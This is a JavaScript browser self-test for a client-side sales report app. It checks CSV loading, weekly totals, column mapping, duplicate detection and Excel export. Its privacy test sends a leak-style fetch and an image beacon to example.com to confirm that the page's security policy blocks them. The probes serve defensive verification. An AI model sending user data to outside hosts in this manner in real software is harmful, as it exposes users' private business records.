// In-browser self-test of the report: real file loading, column matching, duplicates, Excel output, privacy.
// Run with `npm run browser-test`.
const results = [];
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const out = document.getElementById("result");
const publish = (extra = {}) => { const body = JSON.stringify({ results, ...extra }); out.textContent = body; fetch("/__result", { method: "POST", body }).catch(() => {}); };
async function test(name, fn) {
  publish({ partial: true, running: name });
  try { const detail = await fn(); results.push({ name, ok: true, detail: detail ?? "" }); }
  catch (e) { results.push({ name, ok: false, detail: String((e && e.message) || e) }); }
  publish({ partial: true });
}
const assert = (c, m) => { if (!c) throw new Error(m); };
const waitFor = async (fn, what, ms = 8000) => { const t0 = performance.now(); while (performance.now() - t0 < ms) { const v = fn(); if (v) return v; await sleep(50); } throw new Error(`timeout: ${what}`); };

const frame = document.getElementById("app");
const win = frame.contentWindow;
await waitFor(() => frame.contentDocument.readyState === "complete" && win.__app, "app loaded", 15000);
const doc = frame.contentDocument;
const violations = [], errors = [];
win.addEventListener("securitypolicyviolation", (e) => violations.push(`${e.violatedDirective} ${e.blockedURI}`));
win.addEventListener("error", (e) => errors.push(e.message));

const q = (sel) => doc.querySelector(sel);
const kpi = (label) => [...doc.querySelectorAll(".kit-kpi")].find((k) => k.textContent.startsWith(label))?.querySelector(".kit-kpi-value")?.textContent;
const money = (v) => new Intl.NumberFormat("es-MX", { style: "currency", currency: "MXN", maximumFractionDigits: 0 }).format(v);
const onReport = () => doc.querySelector(".rp-top h1");
const csvFile = (name, text) => new File([text], name, { type: "text/csv" });

// independent expectation: sum of the latest week straight from the CSV text
const csvText = await (await fetch("../data/ventas-ejemplo.csv")).text();
const lines = csvText.replace(/^﻿/, "").trim().split("\n").slice(1).map((l) => l.split(","));
const toDay = (s) => { const [d, m, y] = s.split("/").map(Number); return Math.round(Date.UTC(y, m - 1, d) / 86400000); };
const wk = (day) => day - ((((day + 3) % 7) + 7) % 7);
const lastWeek = Math.max(...lines.map((r) => wk(toDay(r[0]))));
const expectedSales = lines.filter((r) => wk(toDay(r[0])) === lastWeek).reduce((s, r) => s + Number(r[9]), 0);

await test("first screen offers the sample and the privacy promise", async () => {
  assert(q(".kit-drop"), "dropzone present");
  assert(/no se sube a ningún servidor/.test(doc.body.textContent), "privacy line present");
  return "dropzone + privacy line";
});

await test("sample data produces the report with the right weekly total", async () => {
  [...doc.querySelectorAll(".kit-drop .kit-btn")].find((b) => b.textContent.includes("ejemplo")).click();
  await waitFor(onReport, "report shown");
  await waitFor(() => doc.querySelectorAll("canvas").length >= 3, "charts");
  assert(kpi("Ventas") === money(expectedSales), `Ventas shows ${kpi("Ventas")}, expected ${money(expectedSales)}`);
  assert(q(".rp-delta"), "change vs previous week shown");
  return `${kpi("Ventas")} (${onReport().textContent})`;
});

await test("choosing another week changes the numbers", async () => {
  const before = kpi("Ventas"), title = onReport().textContent;
  const sel = q(".rp-select");
  sel.value = sel.options[5].value;
  sel.dispatchEvent(new win.Event("change", { bubbles: true }));
  await waitFor(() => onReport().textContent !== title, "week changed");
  assert(kpi("Ventas") !== before, "KPI changed");
  return `${title} -> ${onReport().textContent}`;
});

await test("Excel download has the report sections", async () => {
  const bytes = await win.__app.buildBytes();
  const wb = window.XLSX.read(bytes, { type: "array" });
  assert(wb.SheetNames.join() === "Resumen,Por día,Productos,Sucursales,Vendedores", `sheets: ${wb.SheetNames.join()}`);
  return `${wb.SheetNames.length} sheets, ${bytes.length} bytes`;
});

await test("an export with other column names still works", async () => {
  const text = "Folio,Día,Tienda,Importe\nA1,02/11/2026,Norte,\"$1,200.50\"\nA2,03/11/2026,Sur,800\nA3,10/11/2026,Norte,1000\nA4,11/11/2026,Sur,500\n";
  await win.__app.loadFile(csvFile("raro.csv", text));
  await waitFor(onReport, "report from odd headers");
  assert(kpi("Ventas") === money(1500), `Ventas ${kpi("Ventas")}`);
  assert(kpi("Pedidos") === "2", `Pedidos ${kpi("Pedidos")}`);
  return `latest week ${kpi("Ventas")} from "Folio, Día, Tienda, Importe"`;
});

await test("unknown columns open the column screen and the user can finish", async () => {
  await win.__app.loadFile(csvFile("sin-nombres.csv", "colA,colB\n09/11/2026,100\n10/11/2026,250\n"));
  await waitFor(() => q("#map-date"), "column screen");
  const set = (id, v) => { const s = q(id); s.value = v; s.dispatchEvent(new win.Event("change", { bubbles: true })); };
  assert([...doc.querySelectorAll(".kit-btn")].find((b) => b.textContent === "Continuar").disabled, "Continuar starts disabled");
  set("#map-date", "colA"); set("#map-total", "colB");
  const go = [...doc.querySelectorAll(".kit-btn")].find((b) => b.textContent === "Continuar");
  assert(!go.disabled, "Continuar enabled once date and total are chosen");
  go.click();
  await waitFor(onReport, "report after mapping");
  assert(kpi("Ventas") === money(350), `Ventas ${kpi("Ventas")}`);
  return "mapped colA/colB by hand -> $350";
});

await test("the same file loaded twice is flagged and can be cleaned", async () => {
  await win.__app.loadFile(csvFile("ventas.csv", csvText));
  await waitFor(onReport, "report");
  const once = kpi("Ventas");
  await win.__app.addFiles([csvFile("ventas-otra-vez.csv", csvText)]);
  await waitFor(() => /filas repetidas/.test(doc.body.textContent), "duplicates note");
  assert(kpi("Ventas") !== once, "totals doubled");
  [...doc.querySelectorAll(".rp-notes .kit-btn")].find((b) => b.textContent === "Quitar repetidas").click();
  await waitFor(() => kpi("Ventas") === once, "totals restored");
  return `${once} -> doubled -> ${once}`;
});

await test("an unsupported file shows a clear message", async () => {
  await win.__app.loadFile(new File([new Uint8Array([1, 2, 3])], "foto.png"));
  await waitFor(() => /no es compatible/.test(doc.body.textContent), "error banner");
  assert(q(".kit-banner.error"), "error banner styled");
  return q(".kit-banner.error").textContent;
});

await test("nothing leaves the browser", async () => {
  const external = win.performance.getEntriesByType("resource").map((e) => new URL(e.name).origin).filter((o) => o !== win.location.origin);
  assert(external.length === 0, `third-party requests made by the app: ${external.join(", ")}`);
  let fetchBlocked = false, imgBlocked = false;
  try { await win.fetch("https://example.com/leak?data=1"); } catch { fetchBlocked = true; }
  await new Promise((resolve) => { const i = new win.Image(); i.onerror = () => { imgBlocked = true; resolve(); }; i.onload = resolve; i.src = "https://example.com/beacon.png"; setTimeout(resolve, 2000); });
  assert(fetchBlocked && imgBlocked, "probes to a third-party site were not blocked");
  assert(violations.length >= 2, `CSP reports: ${violations.length}`);
  return `blocked: ${violations.slice(0, 2).join(" | ")}`;
});

await test("no script errors happened during the whole run", async () => {
  assert(errors.length === 0, errors.join(" | "));
  return "clean";
});

publish({ partial: false });
document.title = "DONE";
